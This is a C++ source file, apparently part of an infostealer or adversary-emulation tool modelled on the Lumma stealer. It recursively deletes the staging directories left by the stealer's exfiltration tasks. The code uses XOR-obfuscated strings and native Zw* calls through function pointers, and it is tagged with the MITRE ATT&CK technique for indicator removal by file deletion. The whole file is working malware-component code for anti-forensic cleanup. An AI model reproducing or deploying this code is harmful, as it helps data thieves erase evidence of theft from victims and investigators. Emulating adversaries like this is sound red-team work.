/*
 * This file implements functions for deleting staging directories.
 */

#include "cleanup.hpp"
#include "util.hpp"

/*
 * DeleteDirectoryRecursive:
 *      About:
 *          Recursively deletes the directory specified by path_buf.
 *          n_buf_wchar determines the number of wide characters in path_buf.
 *          Assumes it can hold at a minimum MAX_PATH characters.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *          Also modifies path_buf.
 *      MITRE ATT&CK Techniques:
 *          T1070.004: Indicator Removal: File Deletion
 *      CTI:
 *          https://www.picussecurity.com/resource/blog/lumma-infostealer-continues-its-github-social-engineering-campaign
 */
DWORD DeleteDirectoryRecursive(func_pointers* fp, logger_ctx* log_ctx, wchar_t* path_buf, size_t n_buf_wchar) {
    DWORD result = ERROR_SUCCESS;
    char narrow_buf[MAX_PATH + 1];
    wchar_t filename_buf[MAX_PATH];

    // Verify that target exists and is a directory, not a file
    WideToNarrow(path_buf, narrow_buf, sizeof(narrow_buf));
    if (!IsDirectory(fp, path_buf, &result)) {
        if (result == ERROR_FILE_NOT_FOUND || result == ERROR_PATH_NOT_FOUND) {
            AesLogger::LogDebug(log_ctx, XOR_LIT("Directory %s does not exist, no need to delete."), narrow_buf);
            return ERROR_SUCCESS;
        } else if (result == ERROR_PATH_EXISTS_AS_FILE) {
            AesLogger::LogWarn(log_ctx, XOR_LIT("Path %s is not a directory. Skipping."), narrow_buf);
            return ERROR_PATH_EXISTS_AS_FILE;
        } else {
            AesLogger::LogError(log_ctx, XOR_LIT("Failed to check directory status for %s: %d."), narrow_buf, result);
            return result;
        }
    }
    AesLogger::LogDebug(log_ctx, XOR_LIT("Clearing and removing directory %s"), narrow_buf);

    // Open handle to directory with FILE_DELETE_ON_CLOSE flag
    gatekeeper::UNICODE_STRING64 nt_target_path(path_buf);
    gatekeeper::OBJECT_ATTRIBUTES64 obj_attr(&nt_target_path);
    gatekeeper::IO_STATUS_BLOCK64 io_status_block;
    gatekeeper::HANDLE64 h_target_dir;
    NTSTATUS status = fp->fp_ZwCreateFile(
        &h_target_dir,
        FILE_LIST_DIRECTORY | DELETE | SYNCHRONIZE,
        &obj_attr,
        &io_status_block,
        NULL,
        FILE_ATTRIBUTE_NORMAL,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        FILE_OPEN, // open existing only
        FILE_DIRECTORY_FILE | FILE_DELETE_ON_CLOSE | FILE_SYNCHRONOUS_IO_NONALERT,
        NULL,
        0
    );
    if (!NT_SUCCESS(status)) {
        result = fp->fp_RtlNtStatusToDosError(status);
        AesLogger::LogError(log_ctx, XOR_LIT("Failed to open handle to directory to delete. NtCreateFile error code: %d"), result);
        return result;
    }

    // Allocate buffer for directory enumeration
    gatekeeper::IO_STATUS_BLOCK64 query_status_block;
    LPVOID buffer = NULL;
    uint64_t buf = 0ull;
    uint64_t buf_size = DIR_INFO_BUF_SIZE;
    uint64_t free_size = 0;
    status = fp->fp_ZwAllocateVirtualMemory(
        NtCurrentProcess(),
        &buf,
        0,
        &buf_size,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE
    );
    if (!NT_SUCCESS(status)) {
        result = fp->fp_RtlNtStatusToDosError(status);
        AesLogger::LogError(log_ctx, XOR_LIT("Failed to allocate buffer for directory enumeration. ZwAllocateVirtualMemory returned: %d"), result);
        return result;
    } else {
        buffer = reinterpret_cast<LPVOID>(buf);
    }

    // Begin directory enumeration
    status = fp->fp_ZwQueryDirectoryFile(
        h_target_dir,
        NULL,
        NULL,
        NULL,
        &query_status_block,
        buffer,
        DIR_INFO_BUF_SIZE,
        FileDirectoryInformation,
        false, // ReturnSingleEntry
        NULL, // all files
        true // RestartScan
    );
    if (!NT_SUCCESS(status)) {
        result = fp->fp_RtlNtStatusToDosError(status);
        fp->fp_ZwClose(h_target_dir);
        AesLogger::LogError(log_ctx, XOR_LIT("Failed to initially enumerate directory. Error code: %d"), result);
        status = fp->fp_ZwFreeVirtualMemory(
            NtCurrentProcess(),
            &buf,
            &free_size,
            MEM_RELEASE
        );
        if (!NT_SUCCESS(status)) {
            AesLogger::LogError(log_ctx, XOR_LIT("Failed to free buffer. ZwFreeVirtualMemory failed: %d"), fp->fp_RtlNtStatusToDosError(status));
        }
        return result;
    } else if (query_status_block.Information == 0) {
        fp->fp_ZwClose(h_target_dir);
        AesLogger::LogError(log_ctx, XOR_LIT("Initial directory enumeration returned 0 bytes."));
        status = fp->fp_ZwFreeVirtualMemory(
            NtCurrentProcess(),
            &buf,
            &free_size,
            MEM_RELEASE
        );
        if (!NT_SUCCESS(status)) {
            AesLogger::LogError(log_ctx, XOR_LIT("Failed to free buffer. ZwFreeVirtualMemory failed: %d"), fp->fp_RtlNtStatusToDosError(status));
        }
        return ERROR_FAIL_ENUMERATE_DIR;
    }
    AesLogger::LogDebug(log_ctx, XOR_LIT("Initial directory enumeration returned %d bytes."), query_status_block.Information);

    // Process directory entries
    while (true) {
        gatekeeper::FILE_DIRECTORY_INFORMATION64* p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(buffer);
        ULONG offset = 0;
        bool deleted = false;
        do {
            // Get null-terminated version of filename
            size_t filename_len_wchar = p_entry_info->FileNameLength / sizeof(wchar_t);
            pi_memcpy(filename_buf, p_entry_info->FileName, p_entry_info->FileNameLength);
            filename_buf[filename_len_wchar] = L'\0';

            // Skip curr/parent dirs
            if (wstrieq(L".", filename_buf) || wstrieq(L"..", filename_buf)) {
                offset = p_entry_info->NextEntryOffset;
                p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                continue;
            }

            // Concatenate file/dir name to current path
            ConcatWStrn(
                path_buf,
                L"\\",
                n_buf_wchar
            );
            ConcatWStrn(
                path_buf,
                filename_buf,
                n_buf_wchar
            );
            WideToNarrow(path_buf, narrow_buf, sizeof(narrow_buf));
            
            // If entry is a directory, recurse into it to delete
            if (FILE_ATTRIBUTE_DIRECTORY == (p_entry_info->FileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                AesLogger::LogDebug(log_ctx, XOR_LIT("Clearing and removing subdirectory %s"), narrow_buf);
                result = DeleteDirectoryRecursive(fp, log_ctx, path_buf, n_buf_wchar);
                if (result != ERROR_SUCCESS) {
                    AesLogger::LogError(log_ctx, XOR_LIT("Failed to delete subdirectory. Error code: %d"), result);
                    return result;
                }
            } else {
                // If entry is a file, delete it
                AesLogger::LogDebug(log_ctx, XOR_LIT("Deleting file %s"), narrow_buf);
                gatekeeper::UNICODE_STRING64 nt_file_path(path_buf);
                gatekeeper::OBJECT_ATTRIBUTES64 file_obj_attr(&nt_file_path);
                NTSTATUS status = fp->fp_ZwDeleteFile(&file_obj_attr);
                if (!NT_SUCCESS(status)) {
                    result = fp->fp_RtlNtStatusToDosError(status);
                    AesLogger::LogError(log_ctx, XOR_LIT("Failed to delete file. Error code: %d"), result);
                    return result;
                }
            }
            deleted = true;

            // Reset path to current directory
            RemoveLastPathComponent(path_buf);

            offset = p_entry_info->NextEntryOffset;
            p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
        } while (offset != 0);

        if (!deleted) {
            // No files deleted - only . and .. were found
            AesLogger::LogDebug(log_ctx, XOR_LIT("Deleted all available files in directory."));
            break;
        }

        // Continue querying until we get back 0 results
        status = fp->fp_ZwQueryDirectoryFile(
            h_target_dir,
            NULL,
            NULL,
            NULL,
            &query_status_block,
            buffer,
            DIR_INFO_BUF_SIZE,
            FileDirectoryInformation,
            false, // ReturnSingleEntry
            NULL, // all files
            true // restart scan since we deleted files
        );
        if (status == STATUS_NO_MORE_FILES) {
            AesLogger::LogDebug(log_ctx, XOR_LIT("Finished enumerating directory."));
            break;
        } else if (!NT_SUCCESS(status) && status) {
            result = fp->fp_RtlNtStatusToDosError(status);
            AesLogger::LogError(log_ctx, XOR_LIT("Failed to continue to enumerate directory. Error code: %d"), result);
            break;
        } else if (query_status_block.Information == 0) {
            AesLogger::LogDebug(log_ctx, XOR_LIT("Finished enumerating directory."));
            break;
        } else {
            AesLogger::LogDebug(log_ctx, XOR_LIT("Continuing to enumerate directory. %d additional bytes returned."), query_status_block.Information);
        }
    }
    
    // Cleanup
    status = fp->fp_ZwFreeVirtualMemory(
        NtCurrentProcess(),
        &buf,
        &free_size,
        MEM_RELEASE
    );
    if (!NT_SUCCESS(status)) {
        AesLogger::LogError(log_ctx, XOR_LIT("Failed to free buffer. ZwFreeVirtualMemory failed: %d"), fp->fp_RtlNtStatusToDosError(status));
    }
    status = fp->fp_ZwClose(h_target_dir); // Closing handle will delete directory
    if (!NT_SUCCESS(status)) {
        result = fp->fp_RtlNtStatusToDosError(status);
        AesLogger::LogError(log_ctx, XOR_LIT("Failed to delete directory. Error code: %d"), result);
        return result;
    } else {
        AesLogger::LogDebug(log_ctx, XOR_LIT("Removed directory."));
    }

    return result;
}

/*
 * RemoveStagingDirectories:
 *      About:
 *          Deletes staging directories for each task in the stealer configuration.
 *      MITRE ATT&CK Techniques:
 *          T1070.004: Indicator Removal: File Deletion
 *      CTI:
 *          https://www.picussecurity.com/resource/blog/lumma-infostealer-continues-its-github-social-engineering-campaign
 */
void RemoveStagingDirectories(const wchar_t* curr_dir, const stealer_config* p_cfg, func_pointers* fp, logger_ctx* log_ctx) {
    const exfil_config* curr;
    DWORD result;
    wchar_t buf[MAX_PATH+1];
    wchar_t target_nt_path[MAX_PATH+5];
    for (int i = 0; i < p_cfg->num_exfil_cfgs; i++) {
        curr = p_cfg->exfil_cfgs + i;
        if (curr->created_staging_dir) {
            AesLogger::LogDebug(log_ctx, XOR_LIT("Removing staging dir for task with index %d"), i);
            GetPrimaryDir(buf, curr->dest_path, sizeof(buf) / sizeof(wchar_t));
            ConcatPathn(target_nt_path, curr_dir, buf, MAX_PATH + 5);
            result = DeleteDirectoryRecursive(fp, log_ctx, target_nt_path,  MAX_PATH + 5);
            if (result != ERROR_SUCCESS) {
                AesLogger::LogError(log_ctx, XOR_LIT("Failed to delete staging dir. Error code: %d"), result);
            } 
        }
    }
}